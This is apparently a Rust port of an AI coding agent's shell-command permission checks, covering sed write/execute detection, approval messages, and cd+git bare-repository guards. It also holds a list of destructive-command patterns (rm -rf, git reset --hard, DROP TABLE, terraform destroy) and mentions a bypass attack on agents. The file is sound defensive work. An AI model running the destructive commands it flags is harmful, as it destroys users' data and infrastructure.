                // occurrence must be followed only by safe characters.
                let mut occurrences = 0;
                let mut last = None;
                for (index, ch) in chars.iter().enumerate().skip(2) {
                    if *ch == delim {
                        occurrences += 1;
                        last = Some(index);
                    }
                }
                if occurrences >= 2 {
                    if let Some(last) = last {
                        proper = !chars[last + 1..]
                            .iter()
                            .any(|c| matches!(c, 'w' | 'W' | 'e' | 'E'));
                    }
                }
            }
        }
        if !proper {
            return true;
        }
    }
    // Write commands: [address]w filename, /pattern/w filename.
    if compile(r"^[wW]\s*\S+").is_match(cmd)
        || compile(r"^\d+\s*[wW]\s*\S+").is_match(cmd)
        || compile(r"^\$\s*[wW]\s*\S+").is_match(cmd)
        || compile(r"^/[^/]*/[IMim]*\s*[wW]\s*\S+").is_match(cmd)
        || compile(r"^\d+,\d+\s*[wW]\s*\S+").is_match(cmd)
        || compile(r"^\d+,\$\s*[wW]\s*\S+").is_match(cmd)
        || compile(r"^/[^/]*/[IMim]*,\/[^/]*\/[IMim]*\s*[wW]\s*\S+").is_match(cmd)
    {
        return true;
    }
    // Execute commands.
    if cmd.starts_with('e')
        || compile(r"^\d+\s*e").is_match(cmd)
        || compile(r"^\$\s*e").is_match(cmd)
        || compile(r"^/[^/]*/[IMim]*\s*e").is_match(cmd)
        || compile(r"^\d+,\d+\s*e").is_match(cmd)
        || compile(r"^\d+,\$\s*e").is_match(cmd)
        || compile(r"^/[^/]*/[IMim]*,\/[^/]*\/[IMim]*\s*e").is_match(cmd)
    {
        return true;
    }
    // Substitution flags containing w/W/e/E: `s<d>…<d>…<d>flags`.
    let chars: Vec<char> = cmd.chars().collect();
    if chars.len() >= 2 && chars[0] == 's' && chars[1] != '\\' && chars[1] != '\n' {
        let delim = chars[1];
        let mut occurrences = Vec::new();
        for (index, ch) in chars.iter().enumerate().skip(2) {
            if *ch == delim {
                occurrences.push(index);
            }
        }
        if occurrences.len() >= 2 {
            let flags: String = chars[occurrences[1] + 1..].iter().collect();
            if flags.contains('w')
                || flags.contains('W')
                || flags.contains('e')
                || flags.contains('E')
            {
                return true;
            }
        }
    }
    // Transliterate commands followed by w/W/e/E anywhere.
    if chars.len() >= 2 && chars[0] == 'y' && chars[1] != '\\' && chars[1] != '\n' {
        if chars.iter().any(|c| matches!(c, 'w' | 'W' | 'e' | 'E')) {
            return true;
        }
    }
    false
}

/// `checkSedConstraints`: block dangerous sed commands in any subcommand.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn check_sed_constraints(segments: &[String], mode: PermissionMode) -> PermissionResult {
    for segment in segments {
        let trimmed = js_trim(segment);
        let base = trimmed.split_whitespace().next().unwrap_or("");
        if base != "sed" {
            continue;
        }
        let allow_file_writes = mode == PermissionMode::AcceptEdits;
        if !sed_command_is_allowed_by_allowlist(trimmed, allow_file_writes) {
            return PermissionResult::ask_with_reason(
                "sed command requires approval (contains potentially dangerous operations)",
                PermissionDecisionReason::Other {
                    reason: "sed command contains operations that require explicit approval (e.g., write commands, execute commands)".to_string(),
                },
            );
        }
    }
    PermissionResult::passthrough("No dangerous sed operations detected")
}

// ============================================================================
// Permission value types — the shape legacy `PermissionResult` carries.
// ============================================================================

/// `behavior` of a legacy `PermissionResult`.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum PermissionBehavior {
    Allow,
    Deny,
    Ask,
    Passthrough,
}

/// `z.infer<typeof BashTool.inputSchema>`.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BashInput {
    pub command: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub timeout: Option<serde_json::Value>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
}

impl BashInput {
    pub fn from_command(command: &str) -> Self {
        Self {
            command: command.to_string(),
            ..Self::default()
        }
    }
}

/// `PermissionRuleValue`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PermissionRuleValue {
    pub tool_name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub rule_content: Option<String>,
}

/// `PermissionRule`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PermissionRule {
    pub source: String,
    pub rule_behavior: String,
    pub rule_value: PermissionRuleValue,
}

/// `PermissionDecisionReason` (the variants the ported functions can produce
/// plus the ones `createPermissionRequestMessage` renders).
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "camelCase")]
pub enum PermissionDecisionReason {
    Rule {
        rule: PermissionRule,
    },
    Mode {
        mode: String,
    },
    SubcommandResults {
        /// The legacy value is an insertion-ordered `Map<string, PermissionResult>`.
        reasons: Vec<(String, PermissionResult)>,
    },
    PermissionPromptTool {
        permission_prompt_tool_name: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        tool_result: Option<serde_json::Value>,
    },
    Hook {
        hook_name: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        hook_source: Option<String>,
        #[serde(skip_serializing_if = "Option::is_none")]
        reason: Option<String>,
    },
    AsyncAgent {
        reason: String,
    },
    SandboxOverride {
        reason: String,
    },
    Classifier {
        classifier: String,
        reason: String,
    },
    WorkingDir {
        reason: String,
    },
    SafetyCheck {
        reason: String,
        classifier_approvable: bool,
    },
    Other {
        reason: String,
    },
}

/// `PermissionResult`.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PermissionResult {
    pub behavior: PermissionBehavior,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub message: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub decision_reason: Option<PermissionDecisionReason>,
    /// Permission updates as raw JSON; the schema lives outside this lane.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub suggestions: Option<Vec<serde_json::Value>>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub updated_input: Option<BashInput>,
    /// `blockedPath` of an `ask` result produced by path validation.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub blocked_path: Option<String>,
}

impl PermissionResult {
    pub fn passthrough(message: &str) -> Self {
        Self {
            behavior: PermissionBehavior::Passthrough,
            message: Some(message.to_string()),
            decision_reason: None,
            suggestions: None,
            updated_input: None,
            blocked_path: None,
        }
    }

    #[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
    pub fn ask_with_reason(message: &str, reason: PermissionDecisionReason) -> Self {
        Self {
            behavior: PermissionBehavior::Ask,
            message: Some(message.to_string()),
            decision_reason: Some(reason),
            suggestions: None,
            updated_input: None,
            blocked_path: None,
        }
    }
}

// ============================================================================
// `createPermissionRequestMessage` (utils/permissions/permissions.ts) — the
// branches the ported functions exercise, plus the text templates for the
// remaining decision-reason variants.
// ============================================================================

/// `feature('BASH_CLASSIFIER')` / `feature('TRANSCRIPT_CLASSIFIER')`. The two
/// classifier reason types never arise from the ported pure functions, so the
/// flags stay off here (bundle-time features live outside this lane).
pub const BASH_CLASSIFIER_FEATURE: bool = false;
pub const TRANSCRIPT_CLASSIFIER_FEATURE: bool = false;

/// `plural` from `utils/stringUtils.ts`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn plural(n: usize, word: &str, plural_word: &str) -> String {
    if n == 1 {
        word.to_string()
    } else {
        plural_word.to_string()
    }
}

/// `escapeRuleContent` from `permissionRuleParser.ts`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn escape_rule_content(content: &str) -> String {
    content
        .replace('\\', "\\\\")
        .replace('(', "\\(")
        .replace(')', "\\)")
}

/// `permissionRuleValueToString`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn permission_rule_value_to_string(rule_value: &PermissionRuleValue) -> String {
    match &rule_value.rule_content {
        None => rule_value.tool_name.clone(),
        Some(content) => format!("{}({})", rule_value.tool_name, escape_rule_content(content)),
    }
}

/// `getSettingSourceDisplayNameLowercase`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn permission_rule_source_display_string(source: &str) -> String {
    match source {
        "userSettings" => "user settings",
        "projectSettings" => "shared project settings",
        "localSettings" => "project local settings",
        "flagSettings" => "command line arguments",
        "policySettings" => "enterprise managed settings",
        "cliArg" => "CLI argument",
        "command" => "command configuration",
        "session" => "current session",
        other => other,
    }
    .to_string()
}

/// `permissionModeTitle`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn permission_mode_title(mode: &str) -> String {
    match mode {
        "default" => "Default",
        "plan" => "Plan Mode",
        "acceptEdits" => "Accept edits",
        "bypassPermissions" => "Bypass Permissions",
        "dontAsk" => "Don't Ask",
        "auto" => "Auto mode",
        other => other,
    }
    .to_string()
}

/// `createPermissionRequestMessage`. `strip_for_display` reproduces the
/// legacy `extractOutputRedirections(cmd)`-based display command computation
/// for `Bash` subcommand results (identity for commands without redirections);
/// that helper (`utils/bash/commands.ts` + `ParsedCommand`) is out of lane
/// this wave.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn create_permission_request_message(
    tool_name: &str,
    decision_reason: Option<&PermissionDecisionReason>,
    strip_for_display: &dyn Fn(&str) -> String,
) -> String {
    if let Some(reason) = decision_reason {
        if (BASH_CLASSIFIER_FEATURE || TRANSCRIPT_CLASSIFIER_FEATURE)
            && let PermissionDecisionReason::Classifier { classifier, reason } = reason
        {
            return format!(
                "Classifier '{classifier}' requires approval for this {tool_name} command: {reason}"
            );
        }
        match reason {
            PermissionDecisionReason::Hook {
                hook_name, reason, ..
            } => {
                return match reason {
                    Some(reason) => format!("Hook '{hook_name}' blocked this action: {reason}"),
                    None => {
                        format!("Hook '{hook_name}' requires approval for this {tool_name} command")
                    }
                };
            }
            PermissionDecisionReason::Rule { rule } => {
                let rule_string = permission_rule_value_to_string(&rule.rule_value);
                let source_string = permission_rule_source_display_string(&rule.source);
                return format!(
                    "Permission rule '{rule_string}' from {source_string} requires approval for this {tool_name} command"
                );
            }
            PermissionDecisionReason::SubcommandResults { reasons } => {
                let mut needs_approval: Vec<String> = Vec::new();
                for (cmd, result) in reasons {
                    if matches!(
                        result.behavior,
                        PermissionBehavior::Ask | PermissionBehavior::Passthrough
                    ) {
                        if tool_name == "Bash" {
                            // Strip redirections so filenames are not shown as commands.
                            needs_approval.push(strip_for_display(cmd));
                        } else {
                            needs_approval.push(cmd.clone());
                        }
                    }
                }
                if !needs_approval.is_empty() {
                    let n = needs_approval.len();
                    return format!(
                        "This {tool_name} command contains multiple operations. The following {} {} approval: {}",
                        plural(n, "part", "parts"),
                        plural(n, "requires", "require"),
                        needs_approval.join(", ")
                    );
                }
                return format!(
                    "This {tool_name} command contains multiple operations that require approval"
                );
            }
            PermissionDecisionReason::PermissionPromptTool {
                permission_prompt_tool_name,
                ..
            } => {
                return format!(
                    "Tool '{permission_prompt_tool_name}' requires approval for this {tool_name} command"
                );
            }
            PermissionDecisionReason::SandboxOverride { .. } => {
                return "Run outside of the sandbox".to_string();
            }
            PermissionDecisionReason::WorkingDir { reason } => return reason.clone(),
            PermissionDecisionReason::SafetyCheck { reason, .. }
            | PermissionDecisionReason::Other { reason } => return reason.clone(),
            PermissionDecisionReason::Mode { mode } => {
                let mode_title = permission_mode_title(mode);
                return format!(
                    "Current permission mode ({mode_title}) requires approval for this {tool_name} command"
                );
            }
            PermissionDecisionReason::AsyncAgent { reason } => return reason.clone(),
            PermissionDecisionReason::Classifier { .. } => {}
        }
    }
    format!("Claude requested permissions to use {tool_name}, but you haven't granted it yet.")
}

// ============================================================================
// `commandSemantics.ts` — exit-code interpretation.
// ============================================================================

/// `interpretCommandResult`'s result shape.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CommandResultInterpretation {
    pub is_error: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub message: Option<String>,
}

/// `extractBaseCommand`: the first whitespace-delimited word.
fn js_first_word(text: &str) -> String {
    let trimmed = js_trim(text);
    let mut end = trimmed.len();
    for (offset, ch) in trimmed.char_indices() {
        if is_js_whitespace(ch) {
            end = offset;
            break;
        }
    }
    trimmed[..end].to_string()
}

/// `heuristicallyExtractBaseCommand`: the base command of the last subcommand
/// (that is what decides the exit code).
fn heuristically_extract_base_command(command: &str) -> String {
    let segments = split_command_deprecated(command);
    let last = segments
        .last()
        .filter(|segment| !segment.is_empty())
        .map(String::as_str)
        .unwrap_or(command);
    js_first_word(last)
}

/// `interpretCommandResult`: apply the command-specific exit-code semantics.
pub fn interpret_command_result(
    command: &str,
    exit_code: i64,
    _stdout: &str,
    _stderr: &str,
) -> CommandResultInterpretation {
    let base_command = heuristically_extract_base_command(command);
    match base_command.as_str() {
        // grep/rg: 0 = matches, 1 = no matches, 2+ = error.
        "grep" | "rg" => CommandResultInterpretation {
            is_error: exit_code >= 2,
            message: (exit_code == 1).then(|| "No matches found".to_string()),
        },
        // find: 1 = some directories were inaccessible.
        "find" => CommandResultInterpretation {
            is_error: exit_code >= 2,
            message: (exit_code == 1).then(|| "Some directories were inaccessible".to_string()),
        },
        // diff: 1 = files differ.
        "diff" => CommandResultInterpretation {
            is_error: exit_code >= 2,
            message: (exit_code == 1).then(|| "Files differ".to_string()),
        },
        // test/[: 1 = condition is false.
        "test" | "[" => CommandResultInterpretation {
            is_error: exit_code >= 2,
            message: (exit_code == 1).then(|| "Condition is false".to_string()),
        },
        _ => CommandResultInterpretation {
            is_error: exit_code != 0,
            message: (exit_code != 0).then(|| format!("Command failed with exit code {exit_code}")),
        },
    }
}

// ============================================================================
// `destructiveCommandWarning.ts` — informational destructive-command notes.
// ============================================================================

/// `DESTRUCTIVE_PATTERNS` (pattern source, warning) in legacy order. An empty
/// pattern marks the `git clean` entry, whose negative lookahead is evaluated
/// by [`matches_git_clean_without_dry_run`] (Rust regexes have no lookahead).
const DESTRUCTIVE_PATTERNS: [(&str, &str); 16] = [
    (
        r"\bgit\s+reset\s+--hard\b",
        "Note: may discard uncommitted changes",
    ),
    (
        r"\bgit\s+push\b[^;&|\n]*[ \t](--force|--force-with-lease|-f)\b",
        "Note: may overwrite remote history",
    ),
    ("", "Note: may permanently delete untracked files"),
    (
        r"\bgit\s+checkout\s+(--\s+)?\.[ \t]*($|[;&|\n])",
        "Note: may discard all working tree changes",
    ),
    (
        r"\bgit\s+restore\s+(--\s+)?\.[ \t]*($|[;&|\n])",
        "Note: may discard all working tree changes",
    ),
    (
        r"\bgit\s+stash[ \t]+(drop|clear)\b",
        "Note: may permanently remove stashed changes",
    ),
    (
        r"\bgit\s+branch\s+(-D[ \t]|--delete\s+--force|--force\s+--delete)\b",
        "Note: may force-delete a branch",
    ),
    (
        r"\bgit\s+(commit|push|merge)\b[^;&|\n]*--no-verify\b",
        "Note: may skip safety hooks",
    ),
    (
        r"\bgit\s+commit\b[^;&|\n]*--amend\b",
        "Note: may rewrite the last commit",
    ),
    (
        r"(^|[;&|\n]\s*)rm\s+-[a-zA-Z]*[rR][a-zA-Z]*f|(^|[;&|\n]\s*)rm\s+-[a-zA-Z]*f[a-zA-Z]*[rR]",
        "Note: may recursively force-remove files",
    ),
    (
        r"(^|[;&|\n]\s*)rm\s+-[a-zA-Z]*[rR]",
        "Note: may recursively remove files",
    ),
    (
        r"(^|[;&|\n]\s*)rm\s+-[a-zA-Z]*f",
        "Note: may force-remove files",
    ),
    (
        r"(?i)\b(DROP|TRUNCATE)\s+(TABLE|DATABASE|SCHEMA)\b",
        "Note: may drop or truncate database objects",
    ),
    (
        r#"(?i)\bDELETE\s+FROM\s+\w+[ \t]*(;|"|'|\n|$)"#,
        "Note: may delete all rows from a database table",
    ),
    (
        r"\bkubectl\s+delete\b",
        "Note: may delete Kubernetes resources",
    ),
    (
        r"\bterraform\s+destroy\b",
        "Note: may destroy Terraform infrastructure",
    ),
];

/// Segments of a command up to the first `;`, `&`, `|` or newline.
fn segment_window(text: &str) -> &str {
    let mut end = text.len();
    for (offset, ch) in text.char_indices() {
        if matches!(ch, ';' | '&' | '|' | '\n') {
            end = offset;
            break;
        }
    }
    &text[..end]
}

/// `/\bgit\s+clean\b(?![^;&|\n]*(?:-[a-zA-Z]*n|--dry-run))[^;&|\n]*-[a-zA-Z]*f/`:
/// the negative lookahead is expressed as an explicit scan of the window.
fn matches_git_clean_without_dry_run(command: &str) -> bool {
    let base = compile(r"\bgit\s+clean\b");
    for found in base.find_iter(command) {
        let window = segment_window(&command[found.end()..]);
        if window.contains("--dry-run") {
            continue;
        }
        // `-[a-zA-Z]*n` anywhere in the window.
        let chars: Vec<char> = window.chars().collect();
        let mut has_n_flag = false;
        for (index, ch) in chars.iter().enumerate() {
            if *ch == '-'
                && chars[index + 1..]
                    .iter()
                    .take_while(|c| c.is_ascii_alphabetic())
                    .any(|c| *c == 'n')
            {
                has_n_flag = true;
                break;
            }
        }
        if has_n_flag {
            continue;
        }
        if compile(r"-[a-zA-Z]*f").is_match(window) {
            return true;
        }
    }
    false
}

/// `getDestructiveCommandWarning`: the first matching pattern's note.
pub fn get_destructive_command_warning(command: &str) -> Option<String> {
    for (pattern, warning) in DESTRUCTIVE_PATTERNS {
        let matched = if pattern.is_empty() {
            matches_git_clean_without_dry_run(command)
        } else {
            compile(pattern).is_match(command)
        };
        if matched {
            return Some(warning.to_string());
        }
    }
    None
}

// ============================================================================
// `modeValidation.ts` — permission-mode handling.
// ============================================================================

/// `ACCEPT_EDITS_ALLOWED_COMMANDS`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub const ACCEPT_EDITS_ALLOWED_COMMANDS: [&str; 7] =
    ["mkdir", "touch", "rm", "rmdir", "mv", "cp", "sed"];

#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn validate_command_for_mode(cmd: &str, mode: PermissionMode) -> PermissionResult {
    let trimmed = js_trim(cmd);
    let base = js_first_word(trimmed);
    if base.is_empty() {
        return PermissionResult::passthrough("Base command not found");
    }
    if mode == PermissionMode::AcceptEdits && ACCEPT_EDITS_ALLOWED_COMMANDS.contains(&base.as_str())
    {
        return PermissionResult {
            behavior: PermissionBehavior::Allow,
            message: None,
            decision_reason: Some(PermissionDecisionReason::Mode {
                mode: "acceptEdits".to_string(),
            }),
            suggestions: None,
            updated_input: Some(BashInput::from_command(cmd)),
            blocked_path: None,
        };
    }
    PermissionResult::passthrough(&format!(
        "No mode-specific handling for '{base}' in {} mode",
        mode.as_str()
    ))
}

/// `checkPermissionMode`: auto-allow filesystem commands in Accept Edits mode.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn check_permission_mode(input: &BashInput, mode: PermissionMode) -> PermissionResult {
    if mode == PermissionMode::BypassPermissions {
        return PermissionResult::passthrough("Bypass mode is handled in main permission flow");
    }
    if mode == PermissionMode::DontAsk {
        return PermissionResult::passthrough("DontAsk mode is handled in main permission flow");
    }
    let commands = split_command_deprecated(&input.command);
    for cmd in &commands {
        let result = validate_command_for_mode(cmd, mode);
        if result.behavior != PermissionBehavior::Passthrough {
            return result;
        }
    }
    PermissionResult::passthrough("No mode-specific validation required")
}

/// `getAutoAllowedCommands`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn get_auto_allowed_commands(mode: PermissionMode) -> Vec<&'static str> {
    if mode == PermissionMode::AcceptEdits {
        ACCEPT_EDITS_ALLOWED_COMMANDS.to_vec()
    } else {
        Vec::new()
    }
}

// ============================================================================
// `bashCommandHelpers.ts` — operator/segment permission helpers.
// ============================================================================

/// `CommandIdentityCheckers` from `bashCommandHelpers.ts`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub struct CommandIdentityCheckers<'a> {
    pub is_normalized_cd_command: &'a dyn Fn(&str) -> bool,
    pub is_normalized_git_command: &'a dyn Fn(&str) -> bool,
}

/// The `IParsedCommand` values `checkCommandOperatorPermissions` consumes.
/// Production callers derive them from `ParsedCommand.parse` (tree-sitter),
/// which is out of lane; [`regex_pipe_segments`] is the legacy fallback for
/// the pipe segments.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub struct ParsedCommandView {
    pub pipe_segments: Vec<String>,
    /// `getTreeSitterAnalysis().compoundStructure`, when tree-sitter is
    /// available; `None` selects `isUnsafeCompoundCommand_DEPRECATED`.
    pub tree_sitter_compound: Option<CompoundStructure>,
}

/// `compoundStructure.hasSubshell` / `hasCommandGroup`.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub struct CompoundStructure {
    pub has_subshell: bool,
    pub has_command_group: bool,
}

/// `buildSegmentWithoutRedirections`: strip output redirections before a
/// segment enters permission checking. `strip_output_redirections` must
/// implement `ParsedCommand.withoutOutputRedirections()` (identity when no
/// redirections exist); that parser is out of lane this wave.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
fn build_segment_without_redirections(
    segment_command: &str,
    strip_output_redirections: &dyn Fn(&str) -> String,
) -> String {
    if !segment_command.contains('>') {
        return segment_command.to_string();
    }
    strip_output_redirections(segment_command)
}

/// `segmentedCommandPermissionResult`: check each pipe segment through the
/// full permission system, with the cross-segment `cd`+`git` guard.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn segmented_command_permission_result(
    input: &BashInput,
    segments: &[String],
    has_permission: &mut dyn FnMut(&BashInput) -> PermissionResult,
    checkers: &CommandIdentityCheckers<'_>,
    strip_output_redirections: &dyn Fn(&str) -> String,
) -> PermissionResult {
    // Multiple `cd` commands across all segments require approval.
    let cd_commands = segments
        .iter()
        .filter(|segment| (checkers.is_normalized_cd_command)(js_trim(segment)))
        .count();
    if cd_commands > 1 {
        let reason = PermissionDecisionReason::Other {
            reason: "Multiple directory changes in one command require approval for clarity"
                .to_string(),
        };
        let message =
            create_permission_request_message("Bash", Some(&reason), strip_output_redirections);
        return PermissionResult::ask_with_reason(&message, reason);
    }

    // SECURITY: catch `cd`+`git` split across pipe segments (bare-repository
    // fsmonitor bypass); each segment can itself be a compound command.
    {
        let mut has_cd = false;
        let mut has_git = false;
        for segment in segments {
            for subcommand in split_command_deprecated(segment) {
                let trimmed = js_trim(&subcommand);
                if (checkers.is_normalized_cd_command)(trimmed) {
                    has_cd = true;
                }
                if (checkers.is_normalized_git_command)(trimmed) {
                    has_git = true;
                }
            }
        }
        if has_cd && has_git {
            let reason = PermissionDecisionReason::Other {
                reason: "Compound commands with cd and git require approval to prevent bare repository attacks"
                    .to_string(),
            };
            let message =
                create_permission_request_message("Bash", Some(&reason), strip_output_redirections);
            return PermissionResult::ask_with_reason(&message, reason);
        }
    }

    // Insertion-ordered map of segment -> result (duplicate segments keep the
    // first position and the last result, like a JS `Map`).
    let mut segment_results: Vec<(String, PermissionResult)> = Vec::new();
    for segment in segments {
        let trimmed = js_trim(segment);
        if trimmed.is_empty() {
            continue;
        }
        let mut segment_input = input.clone();
        segment_input.command = trimmed.to_string();
        let result = has_permission(&segment_input);
        match segment_results
            .iter_mut()
            .find(|(command, _)| command == trimmed)
        {
            Some((_, existing)) => *existing = result,
            None => segment_results.push((trimmed.to_string(), result)),
        }
    }

    if let Some((segment_command, segment_result)) = segment_results
        .iter()
        .find(|(_, result)| result.behavior == PermissionBehavior::Deny)
    {
        return PermissionResult {
            behavior: PermissionBehavior::Deny,
            message: segment_result
                .message
                .clone()
                .or_else(|| Some(format!("Permission denied for: {segment_command}"))),
            decision_reason: Some(PermissionDecisionReason::SubcommandResults {
                reasons: segment_results,
            }),
            suggestions: None,
            updated_input: None,
            blocked_path: None,
        };
    }

    if segment_results
        .iter()
        .all(|(_, result)| result.behavior == PermissionBehavior::Allow)
    {
        return PermissionResult {
            behavior: PermissionBehavior::Allow,
            message: None,
            decision_reason: Some(PermissionDecisionReason::SubcommandResults {
                reasons: segment_results,
            }),
            suggestions: None,
            updated_input: Some(input.clone()),
            blocked_path: None,
        };
    }

    let mut suggestions: Vec<serde_json::Value> = Vec::new();
    for (_, result) in &segment_results {
        if result.behavior != PermissionBehavior::Allow
            && let Some(result_suggestions) = &result.suggestions
        {
            suggestions.extend(result_suggestions.clone());
        }
    }
    let decision_reason = PermissionDecisionReason::SubcommandResults {
        reasons: segment_results,
    };
    let message = create_permission_request_message(
        "Bash",
        Some(&decision_reason),
        strip_output_redirections,
    );
    PermissionResult {
        behavior: PermissionBehavior::Ask,
        message: Some(message),
        decision_reason: Some(decision_reason),
        suggestions: if suggestions.is_empty() {
            None
        } else {
            Some(suggestions)
        },
        updated_input: None,
        blocked_path: None,
    }
}

/// `checkCommandOperatorPermissions` / `bashToolCheckCommandOperatorPermissions`
/// with the wrapped `IParsedCommand` supplied as [`ParsedCommandView`].
/// `safety_message` carries the result of `bashCommandIsSafeAsync_DEPRECATED`
/// for unsafe compound commands (out of lane); `None` uses the legacy default
/// text.
#[allow(dead_code)] // PARK: awaiting wiring (TS->Rust migration)
pub fn check_command_operator_permissions(
    input: &BashInput,
    parsed: Option<&ParsedCommandView>,
    safety_message: Option<&str>,
    has_permission: &mut dyn FnMut(&BashInput) -> PermissionResult,
    checkers: &CommandIdentityCheckers<'_>,
    strip_output_redirections: &dyn Fn(&str) -> String,
) -> PermissionResult {
    let Some(parsed) = parsed else {
        return PermissionResult::passthrough("Failed to parse command");
    };

    // 1. Unsafe compound commands (subshells, command groups).
    let is_unsafe_compound = match &parsed.tree_sitter_compound {
        Some(structure) => structure.has_subshell || structure.has_command_group,
        None => is_unsafe_compound_command_deprecated(&input.command),
    };
    if is_unsafe_compound {
        let reason = PermissionDecisionReason::Other {
            reason: safety_message
                .unwrap_or("This command uses shell operators that require approval for safety")
                .to_string(),
        };
        let message =
            create_permission_request_message("Bash", Some(&reason), strip_output_redirections);
        return PermissionResult::ask_with_reason(&message, reason);
    }

    // 2. Piped commands are checked segment by segment.
    if parsed.pipe_segments.len() <= 1 {
        return PermissionResult::passthrough("No pipes found in command");
    }
    let segments: Vec<String> = parsed
        .pipe_segments
        .iter()
        .map(|segment| build_segment_without_redirections(segment, strip_output_redirections))
        .collect();
    segmented_command_permission_result(
        input,
        &segments,
        has_permission,
        checkers,
        strip_output_redirections,
    )
}

// ============================================================================
// `bashPermissions.ts` identity normalizers + the bare-repo probe (wave 3).
// ============================================================================

/// `isNormalizedGitCommand` (`bashPermissions.ts:2567`). Ported here because
/// the wired read-only / path validators consume it through
/// `ReadOnlyDeps::is_normalized_git_command` (the cd+git, bare-repo and
/// git-internal-path gates all ride on it).
pub fn is_normalized_git_command(command: &str, user_type_is_ant: bool) -> bool {
    // Fast path: catch the most common case before any parsing.
    if command.starts_with("git ") || command == "git" {
        return true;
    }
    let stripped = super::path_validation::strip_safe_wrappers(command, user_type_is_ant);
    match parse_shell_tokens(&stripped, &preserve_env) {
        Ok(tokens) => {
            let words: Vec<String> = tokens
                .iter()
                .filter_map(|token| match token {
                    ShellToken::Str(text) | ShellToken::Glob(text) => Some(text.clone()),
                    ShellToken::Op(_) | ShellToken::Comment(_) => None,
                })
                .collect();
            match words.first().map(String::as_str) {
                // Direct git command.
                Some("git") => true,
                // `xargs git ...` runs git in the current directory, so it must
                // be treated as a git command for the cd+git security checks.
                Some("xargs") => words.iter().any(|word| word == "git"),
                _ => false,
            }
        }
        // `/^git(?:\s|$)/.test(stripped)`
        Err(_) => {
            stripped == "git"
                || stripped
                    .strip_prefix("git")
                    .and_then(|rest| rest.chars().next())
                    .is_some_and(is_js_whitespace)
        }
    }
}

/// `isNormalizedCdCommand` (`bashPermissions.ts:2603`). Matches `cd`, `pushd`
/// and `popd` after the safe-wrapper / quote normalization.
pub fn is_normalized_cd_command(command: &str, user_type_is_ant: bool) -> bool {
    let stripped = super::path_validation::strip_safe_wrappers(command, user_type_is_ant);
    match parse_shell_tokens(&stripped, &preserve_env) {
        Ok(tokens) => {
            let first_word = tokens.iter().find_map(|token| match token {
                ShellToken::Str(text) | ShellToken::Glob(text) => Some(text.clone()),
                ShellToken::Op(_) | ShellToken::Comment(_) => None,
            });
            matches!(first_word.as_deref(), Some("cd" | "pushd" | "popd"))
        }
        // `/^(?:cd|pushd|popd)(?:\s|$)/.test(stripped)`
        Err(_) => ["cd", "pushd", "popd"].iter().any(|name| {
            stripped == *name
                || stripped
                    .strip_prefix(name)
                    .and_then(|rest| rest.chars().next())
                    .is_some_and(is_js_whitespace)
        }),
    }
}

/// `commandHasAnyCd` (`bashPermissions.ts:2617`): `splitCommand(command).some(
/// subcmd => isNormalizedCdCommand(subcmd.trim()))` with `splitCommand` bound
/// to `splitCommand_DEPRECATED` (`bashPermissions.ts:89`).
pub fn command_has_any_cd(command: &str, user_type_is_ant: bool) -> bool {
    split_command_deprecated(command)
        .iter()
        .any(|subcmd| is_normalized_cd_command(js_trim(subcmd), user_type_is_ant))
}

/// `isCurrentDirectoryBareGitRepo` (`src/utils/git.ts:876`). True when `cwd`
/// looks like a bare/exploited git directory: no usable `.git` reference and
/// at least one bare-repo indicator (`HEAD` file, `objects/` or `refs/`).
/// Git would then treat `cwd` as the git directory and run hooks from it.
pub fn is_current_directory_bare_git_repo(cwd: &str) -> bool {
    let git_path = std::path::Path::new(cwd).join(".git");
    match std::fs::metadata(&git_path) {
        // Worktree/submodule — Git follows the gitdir reference.
        Ok(stats) if stats.is_file() => return false,
        Ok(stats) if stats.is_dir() => {
            // SECURITY: check isFile(). A `.git/HEAD` created as a DIRECTORY
            // would pass a bare stat but Git rejects it and falls back to cwd
            // discovery.
            if std::fs::metadata(git_path.join("HEAD")).is_ok_and(|head| head.is_file()) {
                // Normal repo — Git won't fall back to cwd.
                return false;
            }
        }
        _ => {}
    }

